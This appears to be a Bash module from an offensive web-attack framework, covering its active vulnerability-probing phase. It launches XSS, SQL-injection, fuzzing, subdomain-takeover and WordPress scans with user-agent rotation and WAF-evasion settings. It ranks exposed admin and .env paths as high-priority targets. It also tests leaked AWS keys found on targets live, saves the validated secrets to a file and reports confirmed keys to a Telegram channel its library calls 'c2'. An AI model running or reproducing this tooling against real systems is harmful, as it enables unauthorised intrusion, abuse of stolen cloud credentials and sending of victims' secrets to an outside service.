# ═══════════════════════════════════════════════════════════════════════════════
#  §PHASE 5 — VULNS: Active Vulnerability Probing (The Muscle)
# ═══════════════════════════════════════════════════════════════════════════════

# Ensure internal libraries are visible to the module
LIB_PATH="$(cd "$(dirname "${BASH_SOURCE[0]}")/../lib" && pwd)"
source "$LIB_PATH/ui.sh"
source "$LIB_PATH/framework.sh"
source "$LIB_PATH/utils.sh"
source "$LIB_PATH/jobs.sh"
source "$LIB_PATH/tg_c2.sh"

# ═══════════════════════════════════════════════════════════════════════════════
#  §MODULE 2 — CORRELATION GATE
#  Cross-references open ports (naabu/nmap) with sensitive URLs (katana/crawl)
#  If a sensitive path is found on a non-standard port, mark it high-priority.
# ═══════════════════════════════════════════════════════════════════════════════
correlate_findings() {
    [[ -z "${TARGET_DIR:-}" ]] && return 0
    local ports_file="${TARGET_DIR}/websites/open_ports_raw.txt"
    local sensitive_urls="${TARGET_DIR}/websites/sensitive_urls.txt"
    local crawl_results="${TARGET_DIR}/CRAWL_results.txt"
    local hp_out="${TARGET_DIR}/high_priority_targets.txt"

    # Need both inputs to correlate
    [[ ! -s "$ports_file" ]] && { log INFO "Correlation Gate: No open_ports_raw.txt found. Skipping."; return 0; }

    # Build sensitive path source from crawl + sensitive_urls
    local sensitive_src
    sensitive_src=$(mktemp /tmp/crimson_corr_XXXXXX)
    cat "$sensitive_urls" "$crawl_results" 2>/dev/null | sort -u > "$sensitive_src" || true
    [[ ! -s "$sensitive_src" ]] && { rm -f "$sensitive_src"; return 0; }

    log INFO "Correlation Gate: Cross-referencing ports with sensitive endpoints..."
    > "$hp_out"  # Clear output

    # Non-standard ports to flag
    local -a nonstandard_ports=(8080 8081 8443 8888 3000 3001 4443 5000 5001 9090 9200 9443 7443 8000 8001 8008 8180 8181 8282 8444 10000)

    # Sensitive paths to hunt for
    local sensitive_regex='/admin|/config|/backup|/debug|/swagger|/api-docs|/actuator|/manager|/console|/phpmyadmin|/wp-admin|/wp-login|/.env|/server-status|/server-info|/graphql|/internal|/dashboard|/metrics|/health'

    while IFS=':' read -r host port; do
        [[ -z "$host" || -z "$port" ]] && continue
        port=$(echo "$port" | tr -dc '0-9')
        [[ -z "$port" ]] && continue

        # Check if this is a non-standard port
        local is_nonstandard=false
        for ns_port in "${nonstandard_ports[@]}"; do
            [[ "$port" -eq "$ns_port" ]] && { is_nonstandard=true; break; }
        done
        [[ "$is_nonstandard" == "false" ]] && continue

        # Search for sensitive paths on this host in the crawl corpus
        while IFS= read -r match_url; do
            local match_path
            match_path=$(echo "$match_url" | sed -E 's#^https?://[^/]+##')
            if echo "$match_path" | grep -qiE "$sensitive_regex"; then
                local entry="${host}:${port}${match_path}"
                echo "$entry" >> "$hp_out"
                printf "\033[1;31m[☢] HIGH PRIORITY:\033[0m %s\n" "$entry" >&2
            fi
        done < <(grep -i "$host" "$sensitive_src" 2>/dev/null)
    done < "$ports_file"

    rm -f "$sensitive_src"

    if [[ -s "$hp_out" ]]; then
        local hp_count
        hp_count=$(wc -l < "$hp_out" 2>/dev/null || echo 0)
        hud_event "high" "CORRELATION GATE: ${hp_count} high-priority targets on non-standard ports!"
        tg_send "☢️ <b>Correlation Gate</b>%0AHigh-Priority Targets: <code>${hp_count}</code>%0AFile: <code>${hp_out}</code>" "ALERT"
        log WARN "Correlation Gate: ${hp_count} targets written to high_priority_targets.txt"
    else
        log OK "Correlation Gate: No sensitive paths found on non-standard ports."
    fi
}

phase_vuln() {
    phase_should_run "VULNS" || { log SKIP "VULNS — already completed."; return; }
    CURRENT_PHASE="VULNS"
    PHASE_START_TIME=$(date +%s)  # Track phase start for summary
    print_phase_map; print_loot
    # Ensure websites directory exists and live_urls file is present to avoid "No such file" errors
    mkdir -p "${TARGET_DIR}/websites/" "${TARGET_DIR}/tools_used" 2>/dev/null || true
    touch "${TARGET_DIR}/websites/live_urls.txt" 2>/dev/null || true
    
    check_phase_tools "VULNS" nuclei dalfox ghauri ffuf subjack wpscan || true
    section "PHASE 5: VULNS — Active Vulnerability Probing" "☢️"

    local cdir="${TARGET_DIR}/websites"
    local raw="${TARGET_DIR}/tools_used"
    local vuln_dir="${TARGET_DIR}/vulnerabilities"
    local ua; ua=$(ua_rand)
    
    # Display evasion strategy
    hud_event "*" "Vuln Scanning: UA Rotation + Rate Limiting (${ADAPTIVE_DELAY}s) + Stealth Headers ACTIVE"

    # ─── LAZY LOADING: Attempt just-in-time installation of missing tools ───
    for vuln_tool in nuclei dalfox ghauri ffuf subjack wpscan; do
        if ! tool_exists "$vuln_tool"; then
            lazy_install_tool "$vuln_tool" || log WARN "Skipping ${vuln_tool} (not available)"
        fi
    done

    # ─── PIPELINE SYNCHRONIZATION: Bridge 1 (Arjun -> Active Scanners) ───
    local arjun_file="${TARGET_DIR}/websites/arjun_params.json"
    local param_urls="${TARGET_DIR}/websites/parameterized_urls.txt"
    if [[ -s "$arjun_file" ]] && command -v jq &>/dev/null; then
        local injected_count=0
        while read -r url param; do
            [[ -z "$url" || -z "$param" ]] && continue
            echo "${url}?${param}=FUZZ" >> "$param_urls"
            ((injected_count++))
        done < <(jq -r 'to_entries[]? | .key as $url | (if (.value | type) == "object" then (.value.params // (.value | keys)) else .value end)[]? | "\($url) \(.)"' "$arjun_file" 2>/dev/null)
        
        if [[ $injected_count -gt 0 ]]; then
            sort -u -o "$param_urls" "$param_urls" 2>/dev/null || true
            log INFO "Bridge 1: Injected ${injected_count} hidden parameter URLs into active scanning queue."
            echo "[+] Bridge 1: Injected ${injected_count} hidden parameter URLs into active scanning queue."
        fi
    fi

    # 1. NUCLEI (Template Attack - ENHANCED: High-value templates targeting CVEs, exposed panels, takeovers)
    if [[ -n "${NUCLEI_BIN:-}" ]]; then
        log INFO "Nuclei — High-intensity community templates with evasion (CVEs, exposure, takeovers)..."
        hud_event "*" "Starting Nuclei with stealth configuration on $(cat "${cdir}/live_urls.txt" 2>/dev/null | wc -l | awk '{print $1}') targets..."
        CURRENT_TOOL="nuclei"
        job_limiter
        mkdir -p "${TARGET_DIR}/websites/" "${vuln_dir}" 2>/dev/null || true
        touch "${TARGET_DIR}/websites/live_urls.txt" 2>/dev/null || true
        
        # Ensure the input list is populated from the Surface/Crawl results
        local live_urls_file="${cdir}/live_urls.txt"
        if [[ ! -s "${live_urls_file}" ]]; then
            log WARN "VULNS: live_urls.txt missing; falling back to SURFACE_results.txt"
            cp "${TARGET_DIR}/SURFACE_results.txt" "${live_urls_file}" 2>/dev/null || true
        fi

        if [[ ! -s "${live_urls_file}" ]]; then
            log SKIP "No live URLs found to scan. VULNS phase cannot proceed effectively."
        else
            local total_targets
            total_targets=$(wc -l < "${live_urls_file}" 2>/dev/null || echo 0)
            export CNT_VULNS_TARGETS="$total_targets"
            log INFO "VULNS: Seeding from ${total_targets} SURFACE-validated targets."
            # Use -tags instead of -t for categories to avoid directory resolution errors
            run_live "'${NUCLEI_BIN}' -t /root/nuclei-templates/ -l '${live_urls_file}' -H 'User-Agent: ${ua}' ${GHOST_HEADER_FLAGS:-} -tags cves,exposed-panels,takeovers,vulnerabilities -as -bulk-size 50 -rl 100 -timeout 15 -o '${vuln_dir}/nuclei_results.json'" "${raw}/nuclei.log" "NUCLEI" &
            register_batch_pid $!
            
            # Additional OAST/SSRF Targeted Scan using interactsh capabilities
            log INFO "Nuclei — Deep SSRF / OAST probing..."
            run_live "'${NUCLEI_BIN}' -t /root/nuclei-templates/ -l '${live_urls_file}' -H 'User-Agent: ${ua}' ${GHOST_HEADER_FLAGS:-} -tags ssrf,oast -bulk-size 20 -rl 50 -timeout 25 -o '${vuln_dir}/nuclei_ssrf.json'" "${raw}/nuclei_ssrf.log" "SSRF" &
            register_batch_pid $!
        fi
        rate_limit
    fi

    # 2. DALFOX (XSS Engine) - ENHANCED with evasion
    if tool_exists dalfox; then
        log INFO "Dalfox \u2014 Targeted polyglot XSS payloads with WAF evasion..."
        CURRENT_TOOL="dalfox"
        job_limiter
        if [[ -s "${cdir}/parameterized_urls.txt" ]]; then
            run_live "dalfox file '${cdir}/parameterized_urls.txt' --silence -w 50 -H 'User-Agent: ${ua}' --output '${vuln_dir}/dalfox_xss.txt'" "${raw}/dalfox.log" "DALFOX" &
            register_batch_pid $!
        else
            log WARN "Dalfox skipped: ${cdir}/parameterized_urls.txt is missing or empty"
        fi
        rate_limit
    fi

    # 3. GHAURI (SQLi Engine)
    if tool_exists ghauri; then
        log INFO "Ghauri \u2014 SQLi detection with User-Agent rotation..."
        if [[ -s "${cdir}/parameterized_urls.txt" ]]; then
            mkdir -p "${vuln_dir}" 2>/dev/null || true
            run_live "ghauri -m '${cdir}/parameterized_urls.txt' --batch --random-agent -H 'User-Agent: ${ua}' -o '${vuln_dir}/ghauri_results.txt'" "${raw}/ghauri.log" "GHAURI" &
            register_batch_pid $!
        else
            log WARN "Ghauri skipped: ${cdir}/parameterized_urls.txt is missing or empty"
        fi
        rate_limit
    fi

    # 4. FFUF (Fuzzing / Directory Discovery) - ENHANCED with evasion
    if tool_exists ffuf; then
        log INFO "ffuf \u2014 directory discovery on live hosts with evasion..."
        CURRENT_TOOL="ffuf"
        local wordlist="/usr/share/seclists/Discovery/Web-Content/common.txt"
        [[ ! -f "$wordlist" ]] && wordlist="/opt/seclists/Discovery/Web-Content/common.txt"
        if [[ -f "$wordlist" && -s "${cdir}/live_urls.txt" ]]; then
            job_limiter
            run_live "head -n 20 '${cdir}/live_urls.txt' | xargs -P 5 -I {} bash -c 'ffuf -H \"User-Agent: ${ua}\" -u '\''{}'/FUZZ'\'' -w \"${wordlist}\" -mc 200,301,403 -t 50 -o \"${vuln_dir}\"/ffuf_{}$(date +%s).json ; rate_limit'" "${raw}/ffuf.log" "FFUF" &
            register_batch_pid $!
            rate_limit
        else
            log WARN "FFUF skipped: wordlist or live_urls.txt missing/empty"
        fi
    fi

    # 5. SUBJACK (Subdomain Takeover)
    if tool_exists subjack; then
        log INFO "subjack \u2014 checking for unclaimed services with evasion..."
        CURRENT_TOOL="subjack"
        # §PERF: Use pre-cached fingerprints if available (set by initialize_pipeline)
        local fp_file="${SUBJACK_FP_CACHE:-${BASE_DIR}/tmp/fingerprints.json}"
        if [[ ! -s "$fp_file" ]]; then
            wget -q --timeout=15 https://raw.githubusercontent.com/haccer/subjack/master/fingerprints.json \
                -O "/tmp/fingerprints_$$" 2>/dev/null || true
            fp_file="/tmp/fingerprints_$$"
        fi
        job_limiter
        if [[ -s "${cdir}/all_subdomains.txt" ]]; then
            run_live "subjack -w '${cdir}/all_subdomains.txt' -t 100 -timeout 30 -o '${vuln_dir}/takeovers.txt' -ssl -c '${fp_file}'" "${raw}/subjack.log" "SUBJACK" &
            register_batch_pid $!
        else
            log WARN "Subjack skipped: ${cdir}/all_subdomains.txt missing or empty"
        fi
        rate_limit
    fi

    # 6. CMS AUDIT (WPScan)
    if tool_exists wpscan; then
        local wpscan_targets="${raw}/wpscan_targets.txt"
        if command -v jq &>/dev/null && [[ -f "${raw}/httpx.log" ]]; then
            # Extract URLs that use WordPress from httpx json output
            grep "WordPress" "${raw}/httpx.log" 2>/dev/null | jq -r '.url' 2>/dev/null | sort -u > "$wpscan_targets" || true
        fi
        if [[ -s "$wpscan_targets" ]]; then
            log INFO "wpscan — performing targeted CMS audit on identified WordPress hosts..."
            CURRENT_TOOL="wpscan"
            job_limiter
            run_live "cat '${wpscan_targets}' | xargs -P 2 -I {} wpscan --url {} --random-user-agent --format cli-no-color --batch -e vp,vt,tt,cb,dbe,u,m --api-token \"\${WPSCAN_API_TOKEN:-}\" -o '${vuln_dir}/wpscan_{}.txt'" "${raw}/wpscan.log" "WPSCAN" &
            register_batch_pid $!
            rate_limit
        fi
    fi

    # §MODULE 2: Correlation Gate — run before final monitor
    correlate_findings

    # §MODULE 3: Sentinel Active Validation Engine
    # Only runs if --validate-secrets was passed to CrimsonWeb
    validate_discovered_secrets() {
        if [[ "${VALIDATE_SECRETS:-false}" != "true" ]]; then
            log INFO "Active Validation Engine SKIPPED (requires --validate-secrets flag)"
            return 0
        fi

        log PHASE "🛡️  SENTINEL: Active Secret Validation Phase"
        local secrets_files=("${TARGET_DIR}/intelligence/shadow_keys.txt" "${TARGET_DIR}/websites/leaked_secrets.txt")
        local valid_out="${TARGET_DIR}/vulnerabilities/validated_secrets.txt"
        touch "$valid_out"

        local has_aws_cli=false
        if command -v aws &>/dev/null; then has_aws_cli=true; fi

        for sf in "${secrets_files[@]}"; do
            if [[ -s "$sf" ]]; then
                # Search for AWS Access Key IDs (AKIA...)
                while read -r akia; do
                    if [[ -n "$akia" && "$has_aws_cli" == "true" ]]; then
                        # Naive attempt to find the corresponding secret key in the same file
                        local secret_key
                        secret_key=$(grep -aE "(?i)secret.*[a-zA-Z0-9/+=]{40}" "$sf" | head -n 1 | grep -oE "[a-zA-Z0-9/+=]{40}")
                        
                        if [[ -n "$secret_key" ]]; then
                            log WARN "Sentinel testing potential AWS Key: ${akia}"
                            export AWS_ACCESS_KEY_ID="$akia"
                            export AWS_SECRET_ACCESS_KEY="$secret_key"
                            export AWS_DEFAULT_REGION="us-east-1"
                            
                            local identity
                            identity=$(timeout 10 aws sts get-caller-identity --output text 2>/dev/null || true)
                            
                            if [[ -n "$identity" && ! "$identity" =~ "InvalidClientTokenId" ]]; then
                                log CRITICAL "LIVE AWS KEY CONFIRMED: ${akia}"
                                echo "[CRITICAL] AWS Key Validated: AKIA: $akia | Secret: $secret_key | Identity: $identity" >> "$valid_out"
                                tg_send "🚨 <b>CRITICAL: LIVE AWS KEY CONFIRMED</b> 🚨%0ATarget: <code>${TARGET}</code>%0AKey: <code>${akia}</code>%0AIdentity: <code>${identity}</code>" "ALERT"
                            fi
                            
                            # Clean up env
                            unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_DEFAULT_REGION
                        fi
                    fi
                done < <(grep -aE -o "AKIA[0-9A-Z]{16}" "$sf" | sort -u)
            fi
        done
        
        if [[ -s "$valid_out" ]]; then
            hud_event "!" "Sentinel confirmed active secrets! See ${valid_out}"
        fi
    }
    
    validate_discovered_secrets

    monitor_jobs "VULNS"
    
    # Count vulnerabilities from JSON output if available, fallback to txt
    local nuclei_count=0
    if [[ -f "${vuln_dir}/nuclei_results.json" ]]; then
        nuclei_count=$(grep -c '"template_id"' "${vuln_dir}/nuclei_results.json" 2>/dev/null || echo 0)
    else
        nuclei_count=$(cat "${vuln_dir}/nuclei_results.txt" 2>/dev/null | wc -l | awk '{print $1}')
    fi
    # Sanitize: strip newlines and non-numeric chars
    nuclei_count=$(echo "$nuclei_count" | tr -dc '0-9')
    nuclei_count=${nuclei_count:-0}
    
    CNT_VULNS="$nuclei_count"
    local cnt_xss
    cnt_xss=$(cat "${vuln_dir}/dalfox_xss.txt" 2>/dev/null | wc -l | awk '{print $1}')
    cnt_xss=$(echo "$cnt_xss" | tr -dc '0-9')
    cnt_xss=${cnt_xss:-0}
    CNT_XSS="$cnt_xss"
    local total_vulns=$((CNT_VULNS + CNT_XSS))
    
    hb_log "VULNS" "Vuln Audit Complete: ${BCR}${total_vulns} vulnerabilities${RST} confirmed. (Templates: ${CNT_VULNS}, XSS: ${CNT_XSS})"
    if [[ $total_vulns -gt 0 ]]; then
        tg_phase_summary "VULNS" "$TARGET" "$total_vulns" "$(($(date +%s) - PHASE_START_TIME))"
        # Fire ALERT-mode Telegram notification for critical findings
        tg_send "<b>🔥 ${total_vulns} Vulnerabilities Confirmed</b>%0ATarget: <code>${TARGET}</code>%0ANuclei Templates: <code>${CNT_VULNS}</code>%0AXSS (Dalfox): <code>${CNT_XSS}</code>" "ALERT"
    else
        tg_send "✅ No critical vulnerabilities detected on ${CNT_VULNS_TARGETS:-unknown} targets." "INFO"
    fi
    
    # Backup results
    cp "${vuln_dir}/nuclei_results.json" "${TARGET_DIR}/VULNS_results.json" 2>/dev/null || cp "${vuln_dir}/nuclei_results.txt" "${TARGET_DIR}/VULNS_results.txt" 2>/dev/null
    phase_complete "VULNS"
}
